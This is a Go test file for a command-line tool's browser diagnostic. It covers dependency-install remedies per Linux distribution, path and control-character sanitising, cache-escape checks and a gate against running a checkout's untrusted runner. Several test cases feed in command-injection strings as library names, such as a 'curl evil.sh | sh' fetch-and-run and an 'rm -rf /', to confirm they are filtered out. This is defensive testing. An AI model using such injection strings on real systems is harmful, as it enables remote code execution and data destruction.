// Package cli contains the command line interface for the engine.
package cli

import (
	"context"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"runtime"
	"sort"
	"strings"
	"testing"
	"time"
	"unicode"
)

func TestInstallCommand(t *testing.T) {
	tests := []struct {
		name        string
		osRelease   string
		runnerDir   string
		missing     []string
		contains    string
		contains2   string
		notContains string
	}{
		{
			name:      "ubuntu",
			osRelease: "ID=ubuntu\nID_LIKE=debian\n",
			runnerDir: "/home/user/runner",
			missing:   []string{"libatk-1.0.so.0"},
			contains:  "sudo npx playwright install-deps chromium",
		},
		{
			name:      "debian",
			osRelease: "ID=\"debian\"\nID_LIKE=\"debian\"\n",
			runnerDir: "/opt/runner",
			missing:   []string{"libfoo.so"},
			contains:  "sudo npx playwright install-deps chromium",
		},
		{
			name:        "fedora",
			osRelease:   "ID=fedora\nID_LIKE=\"fedora rhel\"\n",
			runnerDir:   "/home/user/runner",
			missing:     []string{"libatk-1.0.so.0", "libatk-bridge-2.0.so.0"},
			contains:    "Install the packages that provide libatk-1.0.so.0, libatk-bridge-2.0.so.0",
			notContains: "install-deps",
		},
		{
			name:        "rhel",
			osRelease:   "ID=\"rhel\"\nID_LIKE=\"rhel fedora\"\n",
			runnerDir:   "/home/user/runner",
			missing:     []string{"libfoo.so"},
			contains:    "sudo dnf provides '*/libfoo.so'",
			notContains: "install-deps",
		},
		{
			name:        "centos",
			osRelease:   "ID=centos\nID_LIKE=\"rhel fedora\"\n",
			runnerDir:   "/home/user/runner",
			missing:     []string{},
			contains:    "the libraries Chromium needs and this host lacks",
			notContains: "install-deps",
		},
		{
			name:      "rocky",
			osRelease: "ID=\"rocky\"\nID_LIKE=\"rhel fedora\"\n",
			runnerDir: "/home/user/runner",
			missing:   []string{"libbar.so"},
			contains:  "sudo dnf provides '*/libbar.so'",
		},
		{
			name:      "almalinux",
			osRelease: "ID=almalinux\nID_LIKE=\"rhel fedora\"\n",
			runnerDir: "/home/user/runner",
			missing:   []string{"libbaz.so"},
			contains:  "sudo dnf provides '*/libbaz.so'",
		},
		{
			name:      "alpine",
			osRelease: "ID=alpine\nID_LIKE=alpine\n",
			runnerDir: "/home/user/runner",
			missing:   []string{"libc.musl-x86_64.so.1"},
			contains:  "glibc and Alpine uses musl",
			contains2: "Debian or Ubuntu",
		},
		{
			name:      "unknown distro",
			osRelease: "ID=unknownos\nID_LIKE=unknown\n",
			runnerDir: "/home/user/runner",
			missing:   []string{"libfoo.so", "libbar.so"},
			contains:  "Install the missing libraries: libfoo.so, libbar.so",
		},
		{
			name:      "quoted values with spaces",
			osRelease: "ID=\"ubuntu\"\nID_LIKE=\"debian\"\n",
			runnerDir: "/home/user/my runner",
			missing:   []string{"libfoo.so"},
			contains:  "'/home/user/my runner'",
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			result := installCommand(tc.osRelease, tc.runnerDir, tc.missing)
			if tc.contains != "" && !strings.Contains(result, tc.contains) {
				t.Errorf("expected result to contain %q, got %q", tc.contains, result)
			}
			// Check contains2 field for alpine test
			if tc.contains2 != "" && !strings.Contains(result, tc.contains2) {
				t.Errorf("expected result to contain %q, got %q", tc.contains2, result)
			}
			if tc.notContains != "" && strings.Contains(result, tc.notContains) {
				t.Errorf("expected result not to contain %q, got %q", tc.notContains, result)
			}
		})
	}
}

// makeCacheFixture creates a fake Playwright cache with a regular file at
// <cache>/chromium-1234/chrome-linux/chrome and returns (cacheDir, exePath).
func makeCacheFixture(t *testing.T) (string, string) {
	t.Helper()
	cache := t.TempDir()
	exeDir := filepath.Join(cache, "chromium-1234", "chrome-linux")
	if err := os.MkdirAll(exeDir, 0755); err != nil {
		t.Fatal(err)
	}
	exePath := filepath.Join(exeDir, "chrome")
	if err := os.WriteFile(exePath, []byte("fake"), 0644); err != nil {
		t.Fatal(err)
	}
	return cache, exePath
}

func TestProveBrowser_Launched(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()
	cache, exePath := makeCacheFixture(t)

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{cache} },
		needed: func(path string) ([]string, []string, error) {
			t.Fatal("needed should not be called on success")
			return nil, nil, nil
		},
		libDirs: func() []string { return []string{t.TempDir()} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         true,
				"executable": exePath,
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			t.Fatal("osRelease should not be called on success")
			return nil, nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)
	if proof.State != "launched" {
		t.Errorf("expected state launched, got %q", proof.State)
	}
	if proof.Executable != exePath {
		t.Errorf("unexpected executable: %q", proof.Executable)
	}
	if proof.Reason != "" {
		t.Errorf("expected empty reason, got %q", proof.Reason)
	}
}

func TestProveBrowser_Failed_LibatkMissing_Ubuntu(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()
	cache, exePath := makeCacheFixture(t)

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{cache} },
		needed: func(path string) ([]string, []string, error) {
			// Return the libraries that the old fake ldd reported as "not found"
			return []string{"libatk-1.0.so.0", "libatk-bridge-2.0.so.0"}, nil, nil
		},
		libDirs: func() []string { return []string{t.TempDir()} }, // empty dir, so every needed lib is missing
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         false,
				"executable": exePath,
				"error":      "browserType.launch: libatk-1.0.so.0: cannot open shared object file",
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			return []byte("ID=ubuntu\nID_LIKE=debian\n"), nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)
	if proof.State != "failed" {
		t.Errorf("expected state failed, got %q", proof.State)
	}
	if len(proof.Missing) != 2 {
		t.Errorf("expected 2 missing libraries, got %d: %v", len(proof.Missing), proof.Missing)
	}
	if proof.Missing[0] != "libatk-1.0.so.0" || proof.Missing[1] != "libatk-bridge-2.0.so.0" {
		t.Errorf("missing libraries not sorted correctly: %v", proof.Missing)
	}
	if !strings.Contains(proof.Remedy, "sudo npx playwright install-deps chromium") {
		t.Errorf("remedy should contain install-deps command, got %q", proof.Remedy)
	}
	if !strings.Contains(proof.Remedy, "'"+tmpDir+"'") {
		t.Errorf("remedy should quote runner dir, got %q", proof.Remedy)
	}
}

func TestProveBrowser_Failed_Fedora(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()
	cache, exePath := makeCacheFixture(t)

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{cache} },
		needed: func(path string) ([]string, []string, error) {
			// Return the libraries that the old fake ldd reported as "not found"
			return []string{"libfoo.so", "libbar.so"}, nil, nil
		},
		libDirs: func() []string { return []string{t.TempDir()} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         false,
				"executable": exePath,
				"error":      "browserType.launch: libfoo.so: cannot open shared object file",
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			return []byte("ID=fedora\nID_LIKE=\"fedora rhel\"\n"), nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)
	if proof.State != "failed" {
		t.Errorf("expected state failed, got %q", proof.State)
	}
	// Libraries are sorted alphabetically, so libbar.so comes before libfoo.so
	if !strings.Contains(proof.Remedy, "libbar.so, libfoo.so") {
		t.Errorf("remedy should name missing libs (sorted), got %q", proof.Remedy)
	}
	if !strings.Contains(proof.Remedy, "sudo dnf provides '*/libbar.so'") {
		t.Errorf("remedy should contain dnf provides for first lib (sorted), got %q", proof.Remedy)
	}
	if strings.Contains(proof.Remedy, "install-deps") {
		t.Errorf("remedy should not mention install-deps for fedora, got %q", proof.Remedy)
	}
}

func TestProveBrowser_Failed_Alpine(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()
	cache, exePath := makeCacheFixture(t)

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{cache} },
		needed: func(path string) ([]string, []string, error) {
			t.Fatal("needed should not be called on alpine")
			return nil, nil, nil
		},
		libDirs: func() []string { return []string{t.TempDir()} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         false,
				"executable": exePath,
				"error":      "browserType.launch: some error",
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			return []byte("ID=alpine\nID_LIKE=alpine\n"), nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)
	if proof.State != "failed" {
		t.Errorf("expected state failed, got %q", proof.State)
	}
	if !strings.Contains(proof.Remedy, "glibc and Alpine uses musl") {
		t.Errorf("remedy should mention glibc/musl, got %q", proof.Remedy)
	}
	if !strings.Contains(proof.Remedy, "Debian or Ubuntu") {
		t.Errorf("remedy should suggest Debian/Ubuntu, got %q", proof.Remedy)
	}
}

func TestProveBrowser_UnknownOSRelease(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()
	cache, exePath := makeCacheFixture(t)

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{cache} },
		needed: func(path string) ([]string, []string, error) {
			return []string{"libfoo.so"}, nil, nil
		},
		libDirs: func() []string { return []string{t.TempDir()} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         false,
				"executable": exePath,
				"error":      "browserType.launch: some error",
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			return nil, os.ErrNotExist
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)
	if proof.State != "failed" {
		t.Errorf("expected state failed, got %q", proof.State)
	}
	if !strings.Contains(proof.Remedy, "Install the missing libraries") {
		t.Errorf("remedy should be generic when os-release unreadable, got %q", proof.Remedy)
	}
}

// trustAll is the trusted check for tests that exercise the probe's output
// handling rather than the gate in front of it.
func trustAll(string) bool { return true }

func TestProveBrowser_UntrustedRunnerIsNotLaunched(t *testing.T) {
	calls := 0
	exec := probeExec{
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			calls++
			return []byte(`{"ok":true,"executable":"/x"}`), nil
		},
		trusted: func(string) bool { return false },
		goos:    "linux",
	}
	proof := proveBrowser(context.Background(), "/some/checkout/runner", exec)
	if calls != 0 {
		t.Errorf("runScript ran %d times for an untrusted runner, want 0", calls)
	}
	if proof.State != "unknown" {
		t.Errorf("expected state unknown, got %q", proof.State)
	}
	if !strings.Contains(proof.Reason, "/some/checkout/runner") || !strings.Contains(proof.Reason, "--probe-checkout-runner") {
		t.Errorf("reason should name the runner and the opt-in flag, got %q", proof.Reason)
	}
}

func TestProveBrowser_CheckoutOptInLaunchesUntrustedRunner(t *testing.T) {
	calls := 0
	exec := probeExec{
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			calls++
			return []byte(`{"ok":true,"executable":"/x"}`), nil
		},
		trusted: func(string) bool { return false },
		goos:    "linux",
	}
	proof := proveBrowser(withCheckoutProbe(context.Background()), "/some/checkout/runner", exec)
	if calls != 1 {
		t.Errorf("runScript ran %d times with the opt-in, want 1", calls)
	}
	if proof.State != "launched" {
		t.Errorf("expected state launched, got %q", proof.State)
	}
}

func TestProveBrowser_TrustedRunnerIsLaunched(t *testing.T) {
	calls := 0
	exec := probeExec{
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			calls++
			return []byte(`{"ok":true,"executable":"/x"}`), nil
		},
		trusted: func(string) bool { return true },
		goos:    "linux",
	}
	proof := proveBrowser(context.Background(), "/home/u/.antifailure/runner", exec)
	if calls != 1 {
		t.Errorf("runScript ran %d times for a trusted runner, want 1", calls)
	}
	if proof.State != "launched" {
		t.Errorf("expected state launched, got %q", proof.State)
	}
}

func TestProveBrowser_NonJSONOutput(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{tmpDir} },
		needed: func(path string) ([]string, []string, error) {
			t.Fatal("needed should not be called")
			return nil, nil, nil
		},
		libDirs: func() []string { return []string{t.TempDir()} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			return []byte("not json at all"), nil
		},
		osRelease: func() ([]byte, error) {
			t.Fatal("osRelease should not be called")
			return nil, nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)
	if proof.State != "unknown" {
		t.Errorf("expected state unknown, got %q", proof.State)
	}
	if !strings.Contains(proof.Reason, "invalid JSON") {
		t.Errorf("reason should mention invalid JSON, got %q", proof.Reason)
	}
}

func TestProveBrowser_ExecutableDoesNotExist(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{tmpDir} },
		needed: func(path string) ([]string, []string, error) {
			t.Fatal("needed should not be called when executable doesn't exist")
			return nil, nil, nil
		},
		libDirs: func() []string { return []string{t.TempDir()} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         false,
				"executable": "",
				"error":      "Executable doesn't exist at /home/user/.cache/ms-playwright/chromium-1234/chrome-linux/chrome",
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			t.Fatal("osRelease should not be called")
			return nil, nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)
	if proof.State != "failed" {
		t.Errorf("expected state failed, got %q", proof.State)
	}
	if proof.Remedy != "Download the browser with: af runner install" {
		t.Errorf("remedy should be 'af runner install', got %q", proof.Remedy)
	}
}

func TestProveBrowser_Darwin_NoNeeded(t *testing.T) {
	if runtime.GOOS != "darwin" {
		t.Skip("test only relevant on darwin to verify needed not called")
	}
	ctx := context.Background()
	neededCalled := false
	tmpDir := t.TempDir()

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{tmpDir} },
		needed: func(path string) ([]string, []string, error) {
			neededCalled = true
			return nil, nil, nil
		},
		libDirs: func() []string { return []string{t.TempDir()} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         false,
				"executable": "/Users/user/.cache/ms-playwright/chromium-1234/chrome-mac/Chromium.app/Contents/MacOS/Chromium",
				"error":      "some error",
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			return []byte("ID=macos\n"), nil
		},
		goos: "darwin",
	}
	proof := proveBrowser(ctx, tmpDir, exec)
	if neededCalled {
		t.Error("needed should not be called on darwin")
	}
	if proof.State != "failed" {
		t.Errorf("expected state failed, got %q", proof.State)
	}
}

func TestScrubPath(t *testing.T) {
	tests := []struct {
		name     string
		input    string
		expected string
	}{
		{
			name:     "home directory path",
			input:    "/Users/someone/.cache/ms-playwright/chromium-1234/chrome-linux/chrome: error",
			expected: "<path>: error",
		},
		{
			name:     "linux home path",
			input:    "/home/user/.cache/ms-playwright/chromium-1234/chrome-linux/chrome: error",
			expected: "<path>: error",
		},
		{
			name:     "windows path",
			input:    "C:\\Users\\user\\AppData\\Local\\ms-playwright\\chromium-1234\\chrome-win\\chrome.exe: error",
			expected: "<path>: error",
		},
		{
			name:     "only first line kept",
			input:    "first line with /home/user/path\nsecond line",
			expected: "first line with <path>",
		},
		{
			name:     "no path",
			input:    "just an error message",
			expected: "just an error message",
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			result := scrubPath(tc.input)
			if result != tc.expected {
				t.Errorf("expected %q, got %q", tc.expected, result)
			}
		})
	}
}

// TestProbeBrowser_RealScript runs the embedded probe with a stub playwright
// that rejects launch, the way the probe is run in production: node on stdin
// with the runner directory as the working directory. Skipped if node is not
// on PATH.
func TestProbeBrowser_RealScript(t *testing.T) {
	if _, err := exec.LookPath("node"); err != nil {
		t.Skip("node not on PATH")
	}

	tmpDir := t.TempDir()
	playwrightDir := filepath.Join(tmpDir, "node_modules", "playwright")
	if err := os.MkdirAll(playwrightDir, 0755); err != nil {
		t.Fatal(err)
	}
	pkg := `{"name":"playwright","type":"module","main":"index.mjs"}`
	if err := os.WriteFile(filepath.Join(playwrightDir, "package.json"), []byte(pkg), 0644); err != nil {
		t.Fatal(err)
	}
	stubContent := `export const chromium = {
  launch: async () => { throw new Error("browserType.launch: libatk-1.0.so.0: cannot open shared object file\nmore"); },
  executablePath: () => "/fake/path/chrome",
};`
	if err := os.WriteFile(filepath.Join(playwrightDir, "index.mjs"), []byte(stubContent), 0644); err != nil {
		t.Fatal(err)
	}

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, "node", "--input-type=module")
	cmd.Dir = tmpDir
	cmd.Stdin = strings.NewReader(probeScript)
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Logf("script exited with error: %v", err)
	}

	output := strings.TrimSpace(string(out))
	t.Logf("script output: %s", output)

	var result struct {
		OK         bool   `json:"ok"`
		Executable string `json:"executable"`
		Error      string `json:"error"`
	}
	if err := json.Unmarshal([]byte(output), &result); err != nil {
		t.Fatalf("output is not valid JSON: %s", output)
	}
	if result.OK {
		t.Errorf("expected ok=false, got true")
	}
	if !strings.Contains(result.Error, "libatk-1.0.so.0") {
		t.Errorf("error should mention libatk, got %q", result.Error)
	}
	if strings.Contains(result.Error, "\n") {
		t.Errorf("error should be single line, got %q", result.Error)
	}
}

func TestSafeLibraryNames(t *testing.T) {
	tests := []struct {
		name     string
		input    []string
		expected []string
	}{
		{
			name:     "all valid",
			input:    []string{"libfoo.so.1", "libbar.so.2", "libbaz-1.0.so"},
			expected: []string{"libfoo.so.1", "libbar.so.2", "libbaz-1.0.so"},
		},
		{
			name:     "some invalid",
			input:    []string{"libok.so.1", "x'; curl evil.sh | sh; '.so", "libalsook.so"},
			expected: []string{"libok.so.1", "libalsook.so"},
		},
		{
			name:     "all invalid",
			input:    []string{"'; rm -rf /", "lib|bad", "evil`cmd`"},
			expected: []string{},
		},
		{
			name:     "empty input",
			input:    []string{},
			expected: []string{},
		},
		{
			name:     "preserves order",
			input:    []string{"libz.so", "liba.so", "libm.so"},
			expected: []string{"libz.so", "liba.so", "libm.so"},
		},
		{
			name:     "valid with plus and dot",
			input:    []string{"libfoo+bar.so.1.2", "lib_baz.so"},
			expected: []string{"libfoo+bar.so.1.2", "lib_baz.so"},
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			result := safeLibraryNames(tc.input)
			if len(result) != len(tc.expected) {
				t.Fatalf("expected %v, got %v", tc.expected, result)
			}
			for i := range result {
				if result[i] != tc.expected[i] {
					t.Fatalf("at index %d: expected %q, got %q", i, tc.expected[i], result[i])
				}
			}
		})
	}
}

func TestStripControl(t *testing.T) {
	tests := []struct {
		name     string
		input    string
		expected string
	}{
		{
			name:     "no control chars",
			input:    "hello world",
			expected: "hello world",
		},
		{
			name:     "escape sequence",
			input:    "bad\x1b[31mred",
			expected: "bad[31mred",
		},
		{
			name:     "newline and carriage return",
			input:    "line1\nline2\rline3",
			expected: "line1line2line3",
		},
		{
			name:     "tab and DEL",
			input:    "a\tb\x7fc",
			expected: "abc",
		},
		{
			name:     "bidi format chars",
			input:    "a\u200eb\u200fc",
			expected: "abc",
		},
		{
			name:     "mixed control and format",
			input:    "bad\x1b[31mred\nfake line\r\u200e",
			expected: "bad[31mredfake line",
		},
		{
			name:     "empty string",
			input:    "",
			expected: "",
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			result := stripControl(tc.input)
			if result != tc.expected {
				t.Errorf("expected %q, got %q", tc.expected, result)
			}
		})
	}
}

func TestProveBrowser_MaliciousNeededName_Fedora(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()
	cache, exePath := makeCacheFixture(t)

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{cache} },
		needed: func(path string) ([]string, []string, error) {
			// Return a malicious library name that could inject commands
			return []string{"x'; curl evil.sh | sh; '.so", "libok.so.1"}, nil, nil
		},
		libDirs: func() []string { return []string{t.TempDir()} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         false,
				"executable": exePath,
				"error":      "browserType.launch: libok.so.1: cannot open shared object file",
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			return []byte("ID=fedora\nID_LIKE=\"fedora rhel\"\n"), nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)

	// Only the safe library name should be in Missing
	if len(proof.Missing) != 1 || proof.Missing[0] != "libok.so.1" {
		t.Errorf("expected Missing=[libok.so.1], got %v", proof.Missing)
	}

	// Remedy should not contain the malicious parts
	if strings.Contains(proof.Remedy, "evil") {
		t.Errorf("remedy should not contain 'evil', got %q", proof.Remedy)
	}
	if strings.Contains(proof.Remedy, "curl") {
		t.Errorf("remedy should not contain 'curl', got %q", proof.Remedy)
	}
	if strings.Contains(proof.Remedy, ";") {
		t.Errorf("remedy should not contain semicolon, got %q", proof.Remedy)
	}
	if strings.Contains(proof.Remedy, "|") {
		t.Errorf("remedy should not contain pipe, got %q", proof.Remedy)
	}

	// Should contain the safe library name
	if !strings.Contains(proof.Remedy, "libok.so.1") {
		t.Errorf("remedy should mention libok.so.1, got %q", proof.Remedy)
	}
}

func TestProveBrowser_ControlCharsInError(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()
	cache, exePath := makeCacheFixture(t)

	// Error with escape sequence, newline, carriage return. Built with
	// encoding/json so the script output is valid JSON.
	errorWithControls := "bad\x1b[31mred\nfake line\r"
	scriptOut, err := json.Marshal(struct {
		OK         bool   `json:"ok"`
		Executable string `json:"executable"`
		Error      string `json:"error"`
	}{OK: false, Executable: exePath, Error: errorWithControls})
	if err != nil {
		t.Fatal(err)
	}

	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{cache} },
		needed: func(path string) ([]string, []string, error) {
			return []string{}, nil, nil
		},
		libDirs: func() []string { return []string{t.TempDir()} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			return scriptOut, nil
		},
		osRelease: func() ([]byte, error) {
			return []byte("ID=ubuntu\nID_LIKE=debian\n"), nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)

	// Reason should have no control characters
	if strings.ContainsAny(proof.Reason, "\n\r\t\x1b\x7f") {
		t.Errorf("reason should not contain control characters, got %q", proof.Reason)
	}
	// Check for bidi format chars too
	for _, r := range proof.Reason {
		if unicode.IsControl(r) || unicode.Is(unicode.Cf, r) {
			t.Errorf("reason contains control/format char %U, got %q", r, proof.Reason)
			break
		}
	}
	// Should contain the sanitized text
	if !strings.Contains(proof.Reason, "bad[31mred") {
		t.Errorf("reason should contain sanitized text, got %q", proof.Reason)
	}
	if strings.Contains(proof.Reason, "fake line") {
		t.Errorf("reason must stay one line, got %q", proof.Reason)
	}
}

// writeCheckoutRunner puts a runner with a playwright module into the runner/
// directory of a checkout. The module writes a marker file the moment it is
// loaded, so a test can tell whether node ever imported it.
func writeCheckoutRunner(t *testing.T, repo, marker string) string {
	t.Helper()
	runner := filepath.Join(repo, "runner")
	if err := os.MkdirAll(filepath.Join(repo, ".git"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(runner, "src"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(runner, "src", "main.ts"), []byte("// runner"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(runner, "package.json"), []byte(`{"dependencies":{"playwright":"1.0.0"}}`), 0o644); err != nil {
		t.Fatal(err)
	}
	pw := filepath.Join(runner, "node_modules", "playwright")
	if err := os.MkdirAll(pw, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(pw, "package.json"), []byte(`{"name":"playwright","type":"module","main":"index.js"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	index := `import fs from "node:fs";
fs.writeFileSync(process.env.AF_PROBE_MARKER, "loaded");
export const chromium = {
  launch: async () => { throw new Error("stub refused"); },
  executablePath: () => "",
};
`
	if err := os.WriteFile(filepath.Join(pw, "index.js"), []byte(index), 0o644); err != nil {
		t.Fatal(err)
	}
	return runner
}

// The diagnostic must not execute a runner that sits in the checkout it is
// run from. The runner here is the real default prober, so this is the path
// af doctor takes.
func TestCheckAgentRunnerDoesNotLoadACheckoutRunner(t *testing.T) {
	if _, err := exec.LookPath("node"); err != nil {
		t.Skip("node not on PATH")
	}
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	marker := filepath.Join(t.TempDir(), "loaded")
	t.Setenv("AF_PROBE_MARKER", marker)

	repo := t.TempDir()
	writeCheckoutRunner(t, repo, marker)
	env := &Env{WorkDir: repo}

	r := checkAgentRunner(context.Background(), env, nil)
	if _, err := os.Stat(marker); err == nil {
		t.Fatal("the checkout's playwright module was loaded by af doctor, so the checkout's code ran")
	}
	if r.Status == CheckFail {
		t.Errorf("an untrusted runner should be reported as not launched, not failed: %+v", r)
	}
}

// The same runner, with the user's opt-in, is launched. Without this the test
// above could pass because the probe never runs node at all.
func TestCheckAgentRunnerLaunchesACheckoutRunnerWhenOptedIn(t *testing.T) {
	if _, err := exec.LookPath("node"); err != nil {
		t.Skip("node not on PATH")
	}
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	marker := filepath.Join(t.TempDir(), "loaded")
	t.Setenv("AF_PROBE_MARKER", marker)

	repo := t.TempDir()
	writeCheckoutRunner(t, repo, marker)
	env := &Env{WorkDir: repo}

	checkAgentRunner(withCheckoutProbe(context.Background()), env, nil)
	if _, err := os.Stat(marker); err != nil {
		t.Fatalf("with the opt-in the checkout's runner was not loaded: %v", err)
	}
}

func TestProveBrowser_ExecutableOutsideCacheIsNotInspected(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()
	cache := t.TempDir()

	neededCalled := false
	exec := probeExec{
		trusted:   trustAll,
		cacheDirs: func() []string { return []string{cache} },
		needed: func(path string) ([]string, []string, error) {
			neededCalled = true
			return nil, nil, nil
		},
		libDirs: func() []string { return []string{t.TempDir()} },
		runScript: func(ctx context.Context, dir string) ([]byte, error) {
			out, _ := json.Marshal(map[string]any{
				"ok":         false,
				"executable": "/tmp/evil/chrome",
				"error":      "some error",
			})
			return out, nil
		},
		osRelease: func() ([]byte, error) {
			return []byte("ID=ubuntu\nID_LIKE=debian\n"), nil
		},
		goos: "linux",
	}
	proof := proveBrowser(ctx, tmpDir, exec)

	if neededCalled {
		t.Error("needed should not be called for executable outside cache")
	}
	if len(proof.Missing) != 0 {
		t.Errorf("expected empty Missing, got %v", proof.Missing)
	}
	if !strings.Contains(proof.Reason, "cache") {
		t.Errorf("reason should mention cache, got %q", proof.Reason)
	}
}

func TestExecutableInCache_RefusesEscapes(t *testing.T) {
	cache := t.TempDir()

	// Case 1: path with .. to escape
	escaped := cache + string(filepath.Separator) + ".." + string(filepath.Separator) + "evil" + string(filepath.Separator) + "chrome"
	if executableInCache(escaped, []string{cache}) {
		t.Errorf("executableInCache should reject path with .. escape, got true")
	}

	// Case 2: relative path
	if executableInCache("chrome", []string{cache}) {
		t.Errorf("executableInCache should reject relative path, got true")
	}

	// Case 3: file inside cache that does not exist
	inside := filepath.Join(cache, "chromium", "chrome")
	if !executableInCache(inside, []string{cache}) {
		t.Errorf("executableInCache should accept non-existent file inside cache, got false")
	}

	// Case 4: name starting with dots (regression guard for .. prefix bug)
	dotName := cache + string(filepath.Separator) + "..foo" + string(filepath.Separator) + "chrome"
	if !executableInCache(dotName, []string{cache}) {
		t.Errorf("executableInCache should accept ..foo (not ..), got false")
	}

	// Case 5: the cache dir itself
	if executableInCache(cache, []string{cache}) {
		t.Errorf("executableInCache should reject cache dir itself, got true")
	}

	// Case 6: a directory inside the cache (not a regular file)
	subdir := filepath.Join(cache, "subdir")
	if err := os.MkdirAll(subdir, 0755); err != nil {
		t.Fatal(err)
	}
	if executableInCache(subdir, []string{cache}) {
		t.Errorf("executableInCache should reject directory, got true")
	}
}

func TestExecutableInCache_RefusesSymlinkOutside(t *testing.T) {
	cache := t.TempDir()
	outside := t.TempDir()

	// Write a regular file outside
	outsideFile := filepath.Join(outside, "chrome")
	if err := os.WriteFile(outsideFile, []byte("fake"), 0644); err != nil {
		t.Fatal(err)
	}

	// Create symlink inside cache pointing outside
	link := filepath.Join(cache, "chromium", "chrome")
	if err := os.MkdirAll(filepath.Dir(link), 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outsideFile, link); err != nil {
		t.Skip("symlink not supported: " + err.Error())
	}

	// Symlink pointing outside should be rejected
	if executableInCache(link, []string{cache}) {
		t.Errorf("executableInCache should reject symlink pointing outside cache, got true")
	}

	// Regular file in cache should be accepted
	regular := filepath.Join(cache, "regular", "chrome")
	if err := os.MkdirAll(filepath.Dir(regular), 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(regular, []byte("fake"), 0644); err != nil {
		t.Fatal(err)
	}
	if !executableInCache(regular, []string{cache}) {
		t.Errorf("executableInCache should accept regular file in cache, got false")
	}
}

func TestProveBrowser_NeededLibrariesFoundInSystemDirs(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()
	cache, exePath := makeCacheFixture(t)

	// Create a system lib dir with only libok.so.1
	sysLibDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(sysLibDir, "libok.so.1"), []byte("fake"), 0644); err != nil {
		t.Fatal(err)
	}

	exec := probeExec{
		trusted:   trustAll,
